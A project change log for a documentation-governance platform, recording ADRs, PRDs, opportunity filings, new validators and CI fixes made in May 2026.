"Safety hardening" cluster; ADR-0017 + 4 OPPs in `SUMMARY.md` (per the
deferred SUMMARY.md validator-extension noted in ADR-0016).

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-27 | Authored ADR-0017 (Safety Hardening Roadmap) recording the §16 five-priority order + sequencing for Wave 5 implementation. Filed 4 new OPPs (0033, 0034, 0035, 0036) as the OPP queue. Updated catalogs: `docs/README.md` (ADR-0017 row + 4 OPP rows; validator-enforced), `candidates.md` (new "Safety hardening" cluster with 4 entries), `SUMMARY.md` (ADR-0017 + 4 OPPs manually added per Wave 6-deferred validator extension). | Wave 2b of execution-roadmap §5; safety-security-sweep.md §16 priority order | ADR-0017 |

---

## Wave 2a — Documentation IA Phase 3–4 Decision (`ADR-0016`)

Records the structural decision the IA Restructure Proposal
(`documentation-audit-2026-05-27/ia-restructure-proposal.md`) recommended:
adopt the 9-section target tree (down from 15 top-level sections; max depth
3, down from 4) as the documentation IA going forward. Supersedes Phases
3–4 of ADR-0013 (Phases 0–2 stand as historical record of what shipped).
Authored as multi-PR companion-rule shelter for the Wave 6 IA migration —
mirroring the role ADR-0013 played for Phases 0–2.

Uses operating principle § 9 ("Split Design from Implementation"): ships
the design contract at v1 and explicitly enumerates five deferred
implementation items, each routed to its target Wave. The most consequential
deferral: extending `validate-list-completeness.sh` SUMMARY.md coverage
from modules-only (Wave 1's contract) to also assert ADRs/PRDs/OPPs/
compositions/template subdirectories, deferred to Wave 6 to avoid locking in
a SUMMARY shape that the IA migration reshapes wholesale. In the interim,
manually closes the empirical SUMMARY.md ADR drift surfaced by maintainer
PR #73 (ADR-0015 was missing; ADR-0016 added in the same PR).

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-27 | Authored ADR-0016 (Documentation IA Phase 3–4 Target Structure). Updated ADR-0013 status to note Phases 3–4 supersession. Added ADR-0016 row to `docs/README.md` ADR table (Wave 1 validator-enforced). Manually added ADR-0015 + ADR-0016 to `SUMMARY.md` ADR section to close the empirical SUMMARY drift PR #73 surfaced; validator extension itself deferred to Wave 6 per ADR-0016's Implementation Deferral. | Wave 2a of execution-roadmap §5; refresh-2 § 6 IA Restructure entry | ADR-0016 |

---

## Wave 1 — Structural Enforcement (`validate-list-completeness.sh`)

Closes the cross-cutting "list-completeness drift" class named in the 2026-05-27
documentation audit roadmap (`documentation-audit-2026-05-27/execution-roadmap.md` §4).
The defect: every catalog index (ADR table, OPP table, compositions table,
template directory map, module-library list) had been hand-maintained, and
every recent audit found a sibling table missing a row that had landed on disk.
Refresh-2 §4 recorded the class reproducing within 48 hours of a prior fix.

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-27 | Shipped `validate-list-completeness.sh` — six checks (ADRs, PRDs, OPPs, compositions, template subdirectories, profile modules) assert every on-disk entity is referenced in its canonical index file; wired into CI validators job; added catalog-counts assertion for the new validator (counts 8→9 across `README.md`, `platform/reference/how-to-read.md`, `docs/architecture/diagrams.md`, `docs/_assets/cover-back.svg`); registered with the `VALIDATOR_SCRIPTS` --help loop. Land-green fixing commit: added ADR-0015 row to `docs/README.md` (closes refresh-2 N1); added 2 missing composition rows to `platform/compositions/README.md` (closes refresh-2 M-h); added 3 missing template-subdir sections (agentic-interface, ci, mcp) to `platform/templates/README.md` directory map (drift class caught by the new validator on first run — earned its keep immediately). Drive-by alignment fixes: added `validate-catalog-counts.sh` row to `platform/validators/README.md` script table; refreshed recommended-run-order blocks in `validators/README.md` and `AGENTS.md` to include catalog-counts + list-completeness. | refresh-2 M-j, N1, M-h | n/a *(governance satisfier: this change-log row + Wave 1 of roadmap)* |

---

## Log

| Date | Type | Change | Reason | Owner | ADR/PRD |
| ---- | ---- | ------ | ------ | ----- | ------- |
| 2026-05-28 | Scope | Added `mcp-server-typescript-oss.yaml` starter composition — sibling to `mcp-server-typescript.yaml` covering the maintained-OSS posture: `delivery/self-hosted-oss` (npm provenance, SECURITY.md, version-pin discipline) instead of `delivery/prototype`, `management/project-standard + knowledge-capture` instead of `management/interview-driven`, and `agents/claude-code` alongside `agents/base`. Catalog rows added to `platform/compositions/README.md`, root `README.md`, and `SUMMARY.md` per the list-completeness validator. No module or template changes — consumes the existing catalog. | External consumers forking and republishing an MCP server (toast-mcp-2026-complete as first witness) need npm-provenance, change-log, dependency-log, and distilled-learning discipline out of the box. The prototype composition doesn't supply those, and adding the OSS posture as a sibling composition avoids overloading `mcp-server-typescript.yaml` with conditional comments. | @unclenate | n/a |
| 2026-05-27 | Fix | Excluded `docs/superpowers/plans/**` and `docs/superpowers/specs/**` from the markdownlint scan (`.markdownlint-cli2.jsonc` `ignores`). These are informal session working artifacts (implementation plans, design specs that quote template bodies), not published docs held to the doc-quality bar; they are already excluded from the placeholder scan via `.placeholder-ignore` (specs added in commit 2fd8bda). This mirrors that policy for markdownlint so the two exclusion surfaces stay aligned. Unblocks main, which went red when the managed-fleet G1 plan file (`docs/superpowers/plans/2026-05-25-managed-fleet-delivery-posture.md`) was committed with 22 markdownlint violations. | Routine CI-config alignment; cheap satisfier per operating-principle § 2. The placeholder scan already treats these dirs as informal working-doc surfaces; markdownlint should too, or every committed plan/spec risks turning main red on incidental formatting. | @unclenate | n/a |
| 2026-05-26 | Governance | Discipline-codification: promoted the **deferred-implementations** discipline to a new [operating-principles § 9 *Split Design from Implementation*](../operating-principles.md#9-split-design-from-implementation), citing its three same-session firings (PRD-0011 Option-B rejection / PRD-0013 per-rule machinery deferral / PRD-0014 trace-contract-rule deferral). Added a matching *Implementation Deferral* section to the PRD template (`platform/templates/product/prd.md`) prompting authors to enumerate deferred implementations, their follow-up, and why. Documented the **candidate-stub-with-promotion-criterion** technique as guidance in the opportunity README *template* (`platform/templates/opportunity/README.md`) — deliberately **not** promoted to an operating-principle, since it has only one end-to-end firing (OPP-0032) and its own observation gates operating-principle status on a *second* firing; documenting it now in the README template (capture how-to is policy) rather than candidates.md (organizational index only) follows the ADR-0012 / § 7 org-vs-policy split. Appended dated update notes to the three forecasting observations in `shared-observations.md` so the knowledge surface reflects what landed. | Codifies the two patterns the session itself produced. The deferred-implementations discipline cleared its three-instance bar (high confidence) and was promoted; the candidate-stub pattern had not (one firing) and got lighter-weight template documentation instead — promoting it now would itself violate the candidate-stub discipline it describes. Corrects the earlier loose claim that both patterns had three firings each: only deferred-implementations did. | @unclenate | operating-principles § 9 |
| 2026-05-26 | Scope | Promoted [OPP-0029](../opportunities/OPP-0029-agent-observability.md) `proposed` → `exploring` same-day per the established maintainer-priority cadence (OPP-0004/0005/0006/0007/0026/0032 pattern; sixth same-day OPP→exploring promotion this session). OPP-0029 is the first satellite of the Tula second-pass cluster anchor (OPP-0027) to enter PRD-pass, per OPP-0027's recommended sequencing: *"OPP-0029 (observability) — most concrete, fewest open questions, immediate Tula utility."* Drafted [PRD-0014 — Agent Observability with OpenTelemetry Semantic Conventions](../requirements/PRD-0014-agent-observability.md) as the paired design committing to a **workflow-doc + trace-contract-template v1 scope**: ship the new `architectures/agent-observability` module declaring two required artifacts (`docs/observability/trace-contract.md`, `docs/observability/exporters.md`), the matching templates under `platform/templates/observability/`, and the catalog-counts assertion bumps. **Defer companion-rule machinery** (the trace-contract-update rule + the v2 `validate-trace-contract.sh` validator) to a follow-up OPP/PRD pair — per the *deferred-implementations* discipline named in PRD-0013's paired observation. PRD-0014 covers 11 must-have FRs (module creation; two templates; SUMMARY/docs README/templates README index updates; harness-onboarding + harness-governance SKILL row updates; catalog-counts assertion bumps for modules_profiles +1, modules_all +1, templates +2; self-dogfood validator green; cross-reference network to the upstream Microsoft + Cisco Outshift multi-agent OpenTelemetry semantic conventions) plus 3 should-have FRs (Mermaid trace-flow diagram for Phase 3 of ADR-0013; one-line SKILL references; optional `recommendedSkills` placeholder for a future `harness-observability` skill). PRD takes positions on six open questions and explicitly rejects (1) implementing the trace-contract-update companion rule in v1; (2) implementing `validate-trace-contract.sh` in v1; (3) picking a specific exporter backend (the template names supported backends; the choice is consumer-project); (4) generating instrumentation code; (5) forcing agents to emit traces (module is opt-in); (6) promoting the rationale-expansion-without-rule-change discipline to operating-principles § 9 in this PRD (separate discipline-codification PR). `candidates.md` OPP-0029 row bumped to `(exploring; PRD-0014 in flight, drafted same-day)`. SUMMARY.md and docs/README.md PRD tables extended. OPP-0029 Disposition populated; status flipped exploring. Implementation deferred to a follow-up PR. **Paired observation** appended to `shared-observations.md`: *"Third instance of deferred-implementations discipline confirms the pattern is generalizable"* — the pattern fired three times this session (PRD-0011 / PRD-0013 / PRD-0014), lifting to high-confidence operating-principle candidate. The observation names two ripe follow-up moves: (a) § 9 promotion of the discipline; (b) PRD template "Implementation Deferral" section addition. Both were previously deferred awaiting a third instance; both gates now clear. | Same-day OPP→exploring+PRD draft per the established cadence. The PRD inherits the deferred-implementations discipline named twice already (PRD-0011 Option B rejection; PRD-0013 per-rule machinery deferral) and applies it cleanly to a *new contract surface* — establishing the third instance the pattern needed to lift to high-confidence evidence. The discipline lets v1 ship clean (no companion-rule, no validator) while reserving the enforcement work for v2 — a per-rule PRD that can validate the rule against real consumer adoption rather than racing to ship the rule alongside the contract. The discipline's third firing is itself a load-bearing event: two patterns this session (deferred-implementations *and* candidate-stub-with-promotion-criterion) have now observed three firings each across different topical domains, making both ripe for operating-principles § 9 promotion in a single follow-up discipline-codification PR. This row satisfies the kernel + opportunity-capture + knowledge-capture audit-trail floors tripped by the OPP-0029 status flip + PRD-0014 file creation + shared-observations.md edit. | @unclenate | PRD-0014, OPP-0029 |
| 2026-05-25 | Scope | Added `delivery/managed-fleet` posture: a fifth delivery overlay for teams that operate configuration managing a live host fleet (production blast radius, no external app/distributable). Requires `docs/ops/{fleet-inventory,change-control,config-rollback}.md`; conflicts only with `prototype`; companion rule fires on fleet-topology changes (inventory host files, `host_vars/`). Ships three `templates/ops/` templates and the overlay README. Propagated across README.md, SUMMARY.md, discovery-to-composition.md, harness-onboarding SKILL.md, and templates/README.md. NOT added to HARNESS.md Active Modules (auto-harness does not self-adopt it). Same pass fixes pre-existing drift: SKILL.md internal-platform required-artifacts and README.md missing self-hosted-oss in the delivery row. | Brownfield onboarding of `an IaC fleet repo` surfaced a posture gap: an IaC fleet repo fits none of prototype/production-saas/internal-platform/self-hosted-oss. managed-fleet names the shape and governs its operational risks (uncontrolled apply to live hosts, undocumented topology, no rollback path). Maintainer-authorized during onboarding; integrated to `main` via rebase. | @unclenate | ADR-0015 |
| 2026-05-25 | Documentation | **Phase 2 of ADR-0013 shipped — vocabulary + trust-model + doctrine rationale.** Seven kernel/reference files substantively expanded to close the audit findings the 2026-05-24 documentation audit named under M-a (core vocabulary undefined at point of contact), M-c (glossary gaps — overlay, Bootstrap Complete, Harness Ready, lite manifest, install.sh), M-d (doctrine docs as bare bullet lists; rules without rationale), and H-a (trust-model.md is a 26-line spec for the centerpiece concept). **(1) `platform/reference/glossary.md`** gained six new definitions: *Overlay* (under Core Concepts), *Kernel* (under Core Concepts), and a new **Lifecycle and Bootstrap** section covering *install.sh*, *Lite Manifest*, *Bootstrap Complete*, and *Harness Ready*. Closes M-c entirely. **(2) `platform/core/registry/module-types.md`** gained a Core Concepts block at the top (module / manifest / composition / overlay / kernel / trust tier — the five-definition block the ADR's Phase 2 § 1 explicitly named) and an Anatomy-of-a-Module worked example (the audit ADR's Phase 2 § 6) walking through `architectures/web-app/module.yaml` line-by-line. Closes M-a's "Core Concepts block" and "anatomy" gaps. **(3) `platform/core/kernel/base/trust-model.md`** expanded from 26 lines to ~150 lines: kept the six-tier table verbatim, added an Introduction explaining the model's role + a "Why Six Tiers (and Not Three, or Twelve)" rationale section + a "What the Model Encodes" section (blast-radius principle, two-human-witness threshold at tier 5, per-session authorization, cross-runtime invariance) + an honest "Enforcement Today: Honor Code" section citing OPP-0006 / PRD-0006 for the machine-checkable enforcement work in flight. Closes H-a. **(4-7) The four kernel doctrine docs** — `doctrine.md`, `audit-model.md`, `enforcement-model.md`, `lifecycle-controls.md` — each expanded from bare bullet lists (~25 lines each) to substantive rationale-bearing docs (~80-130 lines each). Every original rule preserved verbatim at the top of each section; rationale prose added below explaining *why the rule exists*, *what failure mode it prevents*, *what alternative was rejected*. The four together close M-d. None of these doctrine docs changed any *rule* — the change class is **rationale-expansion-without-rule-change**, an audience-fit-class fix, not a contract change. Paired observation appended to `shared-observations.md`: *"Doctrine documents expanded with rationale prose — why six, why this boundary, why these stages — without changing any rule"* — names the three-way audit-finding-class taxonomy this session has now exercised (Phase 1 README rebuild = *reorder*; Phase 2 doctrine = *rationale-add*; OPP-0026/PRD-0011 sunset = *rule-change with full ADR machinery*). | Phase 2 was scoped per ADR-0013 § 5 (Phase 2 — Make the mental model click, ~2-3 days). The audit's M-a / M-c / M-d / H-a findings all share a common shape — readers can't tell *why* a rule matters from the rule alone — and the fix is the same shape across all four: keep the rule verbatim, add the rationale. The discipline named in the paired observation (don't change rules when the finding is audience-fit) is the key to landing the six-file expansion as one coherent PR rather than four separate ones: because no rule changes, no companion-rule machinery fires beyond the standard doc-edit audit-trail floor; because the expansion is purely additive, the existing operating-principle § 7 (Align File Boundaries with Change-Class Boundaries) is satisfied (one change-class, one PR). Phase 3 (visual program — embed diagrams #4..#11 into the concept docs that explain them; extend `validate-catalog-counts.sh` to cover Mermaid labels and per M-j list-completeness) and Phase 4 (navigation & catalog hygiene — module README standardization, examples-README refresh, governance-doc banners) remain queued. The Phase 2 work composes naturally with the OPP-0027..0031 cluster's PRD passes: those PRDs will reference the trust-tier model, kernel doctrine, and enforcement categories that Phase 2 makes legible to first-time readers. This row satisfies the kernel + knowledge-capture audit-trail floors tripped by the kernel/glossary/module-types edits. | @unclenate | ADR-0013 |
| 2026-05-25 | Governance | **OPP-0023 accepted + implemented (PRD-0012) — `validate-doc-references` is now consumer-aware.** Removed the `<root>/platform`-must-exist guard from `validate-doc-references.sh`: Pass 1 (the platform/ bare-path dogfood) no-ops via an empty glob when absent, Pass 2 scans the consumer's own `*.md` regardless, so a submodule consumer (platform at `.harness/platform/`) validates its own docs. Exit `2` is now reserved for a missing `<project-root>`; "nothing to scan" is a clean exit `0`. Replaced `test_missing_platform_dir_aborts` (which encoded the buggy exit-2-on-missing-platform contract) with four tests — `test_missing_project_root_aborts` (exit 2), `test_empty_dir_has_nothing_to_scan_and_passes` (exit 0), and two new no-`platform/` consumer fixtures (`consumer-no-platform-valid` → 0, `consumer-no-platform-broken` → 1); the dogfood test is unchanged. Aligned the consumer CI surface: added `validate-doc-references` to `ci-integration.md`'s validators table + minimal workflow (matching `templates/ci/github-actions.yml`, which already included it). Hardened the ripgrep install (`apt-get update &&`) in `templates/ci/github-actions.yml` + the four `ci-integration.md` example workflows (gitlab-ci.yml already ran update). Promoted OPP-0023 proposed → accepted; SUMMARY + docs/README PRD lists gain PRD-0012; one paired observation appended. Full self-test suite green (76 runs) incl. the new fixtures; shellcheck clean; the harness's own doc-references run still green. | Maintainer-directed: draft PRD + implement in one PR. The fix was small because the Ruby was already consumer-safe — only the bash guard forced the failure — confirming OPP-0023's diagnosis. Filed as PRD-0012 (not a bare implementation PR) to keep the OPP→PRD→implement trail and record the resolved design questions (consumer-aware vs remove-from-template; exit-code contract; the no-`platform/` self-test the dogfood masked). apt-get hardening bundled because FR-003 already edits the same CI files. Ships as a v0.5.3 validator-reliability patch. This row satisfies the opportunity-capture + knowledge-capture audit-trail floors tripped by the OPP-0023 acceptance edit; the paired observation satisfies the distillation rule. | @unclenate | PRD-0012, OPP-0023 |
| 2026-05-25 | Scope | Promoted [OPP-0032](../opportunities/OPP-0032-session-cycle-orchestration.md) `proposed` → `exploring` same-day per the established maintainer-priority cadence (OPP-0004/0005/0006/0007/0026 pattern; now five+ instances of same-day OPP→exploring this session). Drafted [PRD-0013 — Session-Cycle Orchestration and Review-Trigger Taxonomy](../requirements/PRD-0013-session-cycle-orchestration.md) as the paired design, committing to a **workflow-doc-only v1 scope**. The PRD covers 9 must-have FRs: (FR-001) create `platform/workflow/session-shape.md` as a new peer to `cycle-end-distillation.md`; (FR-002) document the session-boundary checkpoint taxonomy (session start / work / PR open / PR merge / post-merge / periodic-review / external-event-driven); (FR-003) document the trigger-class taxonomy (PR-boundary / session-boundary / time-boundary / count-boundary / audit-boundary / external-event-driven); (FR-004) audit currently-declared-but-unfired reviews across the codebase with concrete file citations; (FR-005) audit currently-declared-and-fired reviews as the positive baseline (cycle-end distillation rule is the canonical instance); (FR-006) per-unfired-review trigger-class classification; (FR-007) recommended advisory sequencing of follow-up OPPs; (FR-008) cross-references back to PRD-0004 and the OPP-0032 promotion-gate observation; (FR-009) SUMMARY.md + docs/README.md index updates. Two should-have FRs: forward-pointer from cycle-end-distillation.md to session-shape.md (FR-010), one-line reference in harness-governance SKILL.md (FR-011). The Out of Scope table explicitly excludes: implementing any new companion rule (per-rule PRD passes); modifying any existing companion rule; auditing review *quality* (cargo-cult satisfier risk — separate follow-up); forcing a single canonical session shape on consumers (the doc is advisory, not prescriptive); renaming cycle-end-distillation.md; promoting candidate-stub-with-promotion-criterion to operating-principles § 9 in this PRD (bar is two observed firings — currently one). PRD takes positions on six open questions and includes a "v1 covers current state; v2 evolves with the catalog" framing for taxonomy maintenance. `candidates.md` OPP-0032 row bumped to `(exploring; PRD-0013 in flight, drafted same-day)`. SUMMARY.md gains PRD-0013 entry. `docs/README.md` PRD table extended; OPP-0032 status flipped to `exploring`. Implementation deferred to a follow-up PR. | Same-day OPP→exploring+PRD draft per the established cadence. The taxonomy is the *prerequisite* for the per-PRD passes coming for the OPP-0027..0031 cluster — drafting it first means those PRDs can cite the trigger-class vocabulary by name rather than each reinventing the framing. The workflow-doc-only scope-bias is load-bearing: the cost of bundling rule implementations into this PRD is conflating *design work* (deciding which review wants which trigger primitive) with *implementation work* (writing each rule's regex, satisfier set, humanReview text), which operating-principle § 7 (Align File Boundaries with Change-Class Boundaries) explicitly argues against. The session has now exercised the *deferred-implementations* discipline twice: PRD-0011 rejecting Option B (no synthetic trigger added to operating-principles); PRD-0013 deferring all per-rule machinery. Paired observation appended to `shared-observations.md`: *"Deferring rule implementations from the taxonomy PRD preserves the per-rule OPP→PRD discipline"* — names the two-instance pattern explicitly and proposes operating-principles § 9 promotion after a third instance. This row satisfies the kernel + opportunity-capture audit-trail floor + the cycle-end distillation rule's trigger on the OPP status flip and the PRD file creation. | @unclenate | PRD-0013, OPP-0032 |
| 2026-05-25 | Discovery | Filed [OPP-0032 — Session-Cycle Orchestration and Review-Trigger Taxonomy](../opportunities/OPP-0032-session-cycle-orchestration.md), promoted from the candidate-stub previously in `candidates.md`. Two concrete instances accumulated in one session and triggered the promotion gate the stub set: (1) the distilled-learnings dormancy resolved by [OPP-0026](../opportunities/OPP-0026-distilled-learnings-disposition.md) / [ADR-0014](../adr/ADR-0014-sunset-distilled-learnings.md) / [PRD-0011](../requirements/PRD-0011-distilled-learnings-disposition.md) — a declared "dedicated review session" that no automation fired in 40 days; (2) the Tula two-pass discovery captured in [OPP-0027..0031](../opportunities/OPP-0027-frontier-agent-posture.md) plus its paired observation *"Brownfield catalog gaps surface in layers"* — a declared "orthogonal-framing second pass for non-trivial consumers" that no automation scheduled, surfacing only when the maintainer re-read the Tula README. Both instances share the *same structural shape*: a declared review process with a clear forcing-mechanism need, but no automation actually firing it. The harness has positive-template evidence too — the cycle-end distillation rule (PRD-0004) fired correctly on PRs #60/#61/#62 and forced substantive distillations into being each time. OPP-0032's v1 scope-bias is **workflow-doc-only**: produce a taxonomy of session-boundary review checkpoints (session start, work, PR open, PR merge, post-merge, periodic-review, external-event-driven) naming which automation fires at each, audit currently-declared-but-unfired reviews across `cycle-end-distillation.md` / `harness-onboarding/SKILL.md` / `knowledge-capture/README.md` / `operating-principles.md`, and per-review decide v1-vs-v2 whether to propose machinery. Likely v1 output: a new peer workflow doc `platform/workflow/session-shape.md`. Per-rule PRD passes for any new companion rules the taxonomy recommends — preserving the OPP→PRD→implementation cadence per rule, avoiding "ship taxonomy and four rules in one PR." `candidates.md` paragraph rewritten from candidate-stub to filed-OPP row pointing at OPP-0032. `docs/README.md` OPP table extended; `SUMMARY.md` OPP list extended. Status: proposed; Confidence: medium-high. | This is the second instance of the **anchor-satellite filing pattern's promotion gate clearing in one session** — OPP-0007 in the earlier window (canonical-position, with five sibling observations becoming follow-up OPPs), and the candidate-stub-to-OPP promotion here. The discipline named in the OPP itself — *"declared reviews need forcing mechanisms or they silently die"* — is the same architectural class as the declaration-without-enforcement observations captured earlier in the session, but pointed at *review processes* rather than *artifacts*. The session-cycle taxonomy work also composes naturally with several active OPP-cluster items: it would inform Phase 2 of ADR-0013 (the vocabulary work), the per-OPP PRD passes for the OPP-0027..0031 cluster (which will exercise session-boundary review pressure heavily), and the `harness-onboarding` SKILL enhancement the Tula-two-pass observation already recommended. Implementation deferred to a future PRD pass. Paired observation appended to `shared-observations.md`: *"The candidate-stub-to-OPP promotion gate worked end-to-end on first firing"* — substantive distillation about *the promotion-gate that produced this OPP*, not cargo-cult padding (the connection between trigger work and distillation is direct: the OPP exists *because* the gate fired). This row satisfies the kernel + opportunity-capture audit-trail floor + the cycle-end distillation rule's trigger on the OPP file. The candidates.md edit is organizational per ADR-0012. | @unclenate | OPP-0032 |
| 2026-05-25 | Documentation | Closed audit finding **M-f** — `platform/templates/README.md`'s directory map was stale on the three templates added in PR #55 (v0.5.2). Added an **Eval strategy** row to the Testing table (`management/eval-gated-testing`) plus two new sections: **Skills** (`Skill authoring conventions` → `architectures/agent-skill-pack`, optional) and **Deployment** (`Self-hosting guide` → `delivery/self-hosted-oss`). Templates count unchanged (no new files) — index-completeness only. | The three templates shipped in PR #55 with `SUMMARY.md` entries, but their `templates/README.md` directory-map rows were missed — an instance of the M-f / M-j list-completeness drift class the 2026-05-25 audit named (a hand-maintained index falling behind the on-disk set). Closing it keeps the templates reference accurate ahead of the broader Phase 4 templates/module-README standardization. No companion rule requires this (templates/README.md is not a trigger path); logged for traceability of the audit finding. | @unclenate | — |
| 2026-05-25 | Discovery | **Tula second-pass cluster filing — five new OPPs (OPP-0027 anchor + OPP-0028..0031 satellites) + three augmentations.** Second-pass profiling of the Tula README on 2026-05-25 against a different framing question than the first pass ("what enterprise-AI-platform infrastructure does this commit to?" vs. the first pass's "what product shape and safety constraints apply?") surfaced a coherent cluster of catalog gaps the first pass missed entirely. Filed as an **anchor + four satellites** following the OPP-0007 precedent: **[OPP-0027 (anchor)](../opportunities/OPP-0027-frontier-agent-posture.md)** — `management/frontier-agent-posture` overlay declaring a project commits to enterprise-AI-platform standards from skill #1 (Microsoft Foundry agent patterns). **[OPP-0028](../opportunities/OPP-0028-ai-foundry-target.md)** — `architectures/ai-foundry-target` with enumerated `foundries:` field (Microsoft / Azure AI Foundry, NVIDIA AI Foundry, Palantir Foundry/AIP, AWS Bedrock Agents, Google Vertex Agents, IBM watsonx Orchestrate). **[OPP-0029](../opportunities/OPP-0029-agent-observability.md)** — `architectures/agent-observability` with required `docs/observability/trace-contract.md` following the Microsoft + Cisco Outshift multi-agent OpenTelemetry semantic conventions. **[OPP-0030](../opportunities/OPP-0030-intelligent-model-routing.md)** — `architectures/intelligent-model-routing` with required `docs/architecture/model-routing.md`; healthcare-specific models (MedGemma 4B/27B, MedASR, MedImageInsight, CXRReportGen) named in the suggested-providers list. **[OPP-0031](../opportunities/OPP-0031-agent-defense-in-depth.md)** — `architectures/agent-defense-in-depth` capturing Microsoft's four mutually-reinforcing patterns (agents-as-microservices, least-permissions, deterministic human-in-the-loop, agent-identity) with required `docs/security/agent-defense-in-depth.md` + `docs/security/append-only-action-log.md`. **Three substantive augmentations** to existing OPPs: [OPP-0015](../opportunities/OPP-0015-regulated-compliance-test-kits.md) gains *(B1)* BAA-tier LLM gateway governance and *(B2)* EU AI Act compliance test-kit integration (Microsoft Purview Compliance Manager, Credo AI, Saidot) as two named sub-shapes of the external-test-kit pattern. [OPP-0019](../opportunities/OPP-0019-eval-gated-testing-posture.md) gains the *three-stage eval lifecycle* dimension (dev → CI → production-traffic); v1's CI-stage coverage remains the floor, with production-traffic stage marked as a v2 OPP candidate. [OPP-0021](../opportunities/OPP-0021-delivery-self-hosted-oss.md) gains an optional `OPEN_CORE.md` template for self-hosted-OSS projects with a proprietary commercial extension (Tula/Aria as the reference instance). One paired process observation appended to `shared-observations.md`: *"Brownfield catalog gaps surface in layers — the first profile pass catches product-shape gaps; a second pass catches platform-layer gaps"* — generalizes the two-pass discipline as a process pattern; recommends `harness-onboarding` SKILL prompt for the framing question explicitly and budget two passes for non-trivial consumers. `candidates.md` gains a new sub-cluster *"From Tula second-pass — enterprise-AI-platform layering (2026-05-25)"* under the existing "Brownfield catalog coverage" cluster, paired with the existing first-pass "From Tula" sub-cluster. `docs/README.md` OPP table extended with OPP-0027..0031; `SUMMARY.md` OPP list extended. All five new OPPs at `proposed`; no PRD pass yet. | The first Tula pass (PR #53, 2026-05-24) caught the *product shape* and *healthcare-specific safety* dimensions — five OPPs (0018..0022) covering eval-gated skill-pack architecture, binary-eval testing posture, self-hosted-OSS delivery, evaluation tooling in toolchain, patient-facing health-agent safety. The second pass against the same project, after the catalog had digested the first-pass filings, caught the *enterprise-AI-platform layer* the first pass missed: foundry-targeting, observability, model routing, defense-in-depth. Both passes are correct; both are incomplete on their own. The discipline named in the paired observation generalizes: each brownfield onboarding pass should declare its framing question explicitly, and non-trivial consumers (especially agent-native ones) warrant at least one orthogonal-framing second pass. This is also a strong second instance for the *session-cycle orchestration candidate* in `candidates.md` — the missing review pattern named there is exactly "second-pass onboarding against a different framing question." The cluster's filing-as-anchor-plus-satellites is the second instance of the anchor-satellite pattern after OPP-0007; the pattern is now observed twice with concrete evidence. Implementation deferred to per-OPP PRD passes when each satellite's priority surfaces; the anchor OPP-0027 is the umbrella under which v1 PRDs would compose. This row satisfies the kernel + opportunity-capture + knowledge-capture audit-trail floor tripped by the five new OPP files + three OPP edits + shared-observations edit. | @unclenate | OPP-0027, OPP-0028, OPP-0029, OPP-0030, OPP-0031; aug OPP-0015, OPP-0019, OPP-0021 |
| 2026-05-25 | Governance | **PRD-0011 implementation shipped — `distilled-learnings.md` sunset, consolidated into `operating-principles.md`.** All 13 must-have FRs + 3 should-have FRs landed in one bundle. (FR-001..FR-004) `knowledge-capture/module.yaml` v1.1.0 → v1.2.0 — removed `docs/knowledge/distilled-learnings.md` from `requiredArtifacts`, removed it from rule #4's `requiredAny` satisfier list, removed rule #3 (the audit-trail rule that gated edits to the file), removed its `sensitivePaths` block. (FR-005) `docs/knowledge/distilled-learnings.md` rewritten as a one-paragraph dormancy pointer to `operating-principles.md`. (FR-006) `cycle-end-distillation.md` decision tree updated from three destinations to two. (FR-007) `knowledge-capture` README rewritten: two files in docs/knowledge/; agent-behavior step 4 updated to "promote patterns to operating-principles when they crystallize"; Companion Rules section updated (rule #3 dropped). (FR-008) `docs/knowledge/README.md` rewritten with new evidence-driven promotion section replacing the old Distillation Cadence. (FR-009) `docs/operating-principles.md` gained an explicit header note claiming the curated longitudinal destination role — **no synthetic trigger added**, per the discipline named in the prior sunset-PRD observation. (FR-010) [ADR-0014 — Sunset `distilled-learnings.md`](../adr/ADR-0014-sunset-distilled-learnings.md) accepted: records the decision, alternatives weighed (B revive, C clarify), rejection rationale, explicit revisit triggers. (FR-011) All 8 validators green; markdownlint clean on 311 files. (FR-012) Diagram 5 SATISFIERS subgraph reduced from 3 nodes to 2; historical note added. (FR-013) `HARNESS.md` knowledge-surfaces row updated to point at `operating-principles.md` with a historical pointer to the dormant file. (FR-014) Template-side dormancy stub mirror at `platform/templates/knowledge/distilled-learnings.md` with three migration options for existing consumers. (FR-015) `platform/templates/README.md` directory-map row marked dormant. **Bonus reconciliations** in the same bundle: `.markdownlint-cli2.jsonc` exclusions for both distilled-learnings.md files lifted (the audit-trail rule motivating those exclusions was just removed; dormancy stubs are ordinary markdown now). `SUMMARY.md` ADR list reconciled — added ADR-0013 (missed in the Phase 1 ship) and ADR-0014. `docs/README.md` ADR table + PRD table extended; OPP-0026 flipped exploring → accepted; PRD-0011 flipped Proposed → Accepted. Sample-project Stop-event hook (`platform/examples/sample-projects/node-web-saas-postgres/.claude/hooks/distillation-prompt.sh`) updated: regex now matches two destinations; prompt destination list updated. Paired observation appended to `shared-observations.md`: *"The distilled-learnings sunset shipped — the sunset-PRD discipline carried through to implementation"* — satisfies the PRD-0011 acceptance criterion AND the cycle-end-distillation rule fired by this PR's ADR + module.yaml + OPP edits. | **Bundling rationale:** the 16 FRs (13 must-have + 3 should-have) compose into a single well-scoped PR exactly as PRD-0011 anticipated. The discipline named in the prior session's sunset-PRD observation was **exercised concretely**: operating-principles.md gained the explicit curated-destination claim but no synthetic trigger was added — the failure mode that killed distilled-learnings was structurally ruled out at the surviving destination. The cycle-end-distillation rule's behavior is unchanged; only its satisfier surface area shrank. The markdownlint-exclusion and SUMMARY.md ADR-list reconciliations are direct instances of the M-j list-completeness drift class — fixed in-bundle for the same reason the Phase 0.5 bundle fixed SUMMARY.md's OPP-list drift. Same-day OPP→exploring+PRD→accepted+ADR→implementation cadence — fifth instance this session (after OPP-0004/0005/0006/0007). This row satisfies the kernel + opportunity-capture + knowledge-capture + ADR audit-trail floors tripped by the bundle's module.yaml + OPP + ADR + PRD + workflow edits. | @unclenate | PRD-0011, ADR-0014, OPP-0026 |
